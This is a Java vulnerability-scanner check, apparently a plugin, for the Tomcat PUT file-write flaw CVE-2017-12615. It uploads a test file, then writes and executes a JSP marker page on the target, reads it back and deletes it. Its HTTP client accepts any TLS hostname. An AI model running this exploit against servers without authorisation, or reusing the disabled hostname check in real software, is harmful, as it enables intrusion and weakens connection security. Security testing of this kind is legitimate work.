import java.io.IOException;
import java.util.concurrent.TimeUnit;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.SSLSession;
import okhttp3.MediaType;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class CVE_2017_12615 {
    private String name = "PUT\u4efb\u610f\u6587\u4ef6\u5199\u5165\u6f0f\u6d1e(CVE-2017-12615)";
    private String descript = "Tomcat PUT\u65b9\u6cd5\u4efb\u610f\u5199\u6587\u4ef6\u6f0f\u6d1e,\u662f\u7531\u4e8e\u914d\u7f6e\u4e0d\u5f53\uff08\u975e\u9ed8\u8ba4\u914d\u7f6e\uff09\uff0c\u5bfc\u81f4\u53ef\u4ee5\u4f7f\u7528PUT\u65b9\u6cd5\u4e0a\u4f20\u4efb\u610f\u6587\u4ef6\uff0c\u4f46\u9650\u5236\u4e86jsp\u540e\u7f00\uff0c\u4e0d\u8fc7\u5bf9\u4e8e\u4e0d\u540c\u5e73\u53f0\u6709\u591a\u79cd\u7ed5\u8fc7\u65b9\u6cd5";
    private String code = "CVE-2017-12615";
    HostnameVerifier hostnameVerifier = new HostnameVerifier(){

        @Override
        public boolean verify(String hostname, SSLSession session) {
            return true;
        }
    };
    private final OkHttpClient okHttpClient = new OkHttpClient.Builder().connectTimeout(120L, TimeUnit.SECONDS).readTimeout(120L, TimeUnit.SECONDS).writeTimeout(120L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).build();

    public String Check(String target) throws IOException {
        Object in = null;
        String payloadUrl = target + "test_.txt";
        Request.Builder builder = new Request.Builder();
        MediaType JSON = MediaType.parse("text/xml' charset=utf-8");
        RequestBody body = RequestBody.create(JSON, "0");
        Request request = builder.put(body).url(payloadUrl).build();
        try {
            Response response = this.okHttpClient.newCall(request).execute();
            if (response.code() == 201) {
                return "\u5b58\u5728" + this.name;
            }
            return "\u672a\u53d1\u73b0" + this.name;
        }
        catch (IOException e) {
            System.out.println(e.toString());
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u53d1\u73b0 " + this.name;
        }
    }

    public String Verify(String target, String callbackDomain) throws IOException {
        String marker = "art" + Long.toHexString(System.nanoTime());
        String filename = marker + ".jsp";
        String fileUrl = target + filename;
        String jsp = "<% out.println(\"" + marker + "\"); %>";
        OkHttpClient client = new OkHttpClient.Builder().connectTimeout(8L, TimeUnit.SECONDS).readTimeout(10L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).build();
        MediaType type = MediaType.parse("text/plain; charset=utf-8");
        int putCode;
        try {
            Response put = client.newCall(new Request.Builder().put(RequestBody.create(type, jsp)).url(fileUrl).build()).execute();
            putCode = put.code();
        }
        catch (IOException e) {
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u786e\u8ba4 " + this.name;
        }
        int getCode = -1;
        String body = "";
        try {
            Response get = client.newCall(new Request.Builder().get().url(fileUrl).build()).execute();
            getCode = get.code();
            body = get.body() == null ? "" : get.body().string();
        }
        catch (IOException e) {
            System.out.println(e.toString());
        }
        try {
            client.newCall(new Request.Builder().delete().url(fileUrl).build()).execute();
        }
        catch (Exception exception) {
            // empty catch block
        }
        if (getCode == 200 && body.contains(marker) && !body.contains("out.println")) {
            return "\u5df2\u9a8c\u8bc1\uff1a\u5199\u5165 JSP \u5e76\u56de\u8bfb\u6267\u884c\u6210\u529f\uff08" + filename + "\uff09\uff0c\u5b58\u5728\u4efb\u610f\u6587\u4ef6\u5199\u5165";
        }
        return "\u672a\u786e\u8ba4\uff1aPUT \u8fd4\u56de " + putCode + "\uff0cGET \u8fd4\u56de " + getCode + "\uff08\u8be5\u670d\u52a1\u5668\u53ef\u80fd\u7981\u6b62\u4e86 JSP \u6216\u4e0d\u53ef\u8bbf\u95ee\uff09";
    }

    public static void main(String[] args) throws IOException {
        CVE_2017_12615 c = new CVE_2017_12615();
        System.out.println(c.Check("http://127.0.0.1:8081/"));
    }
}
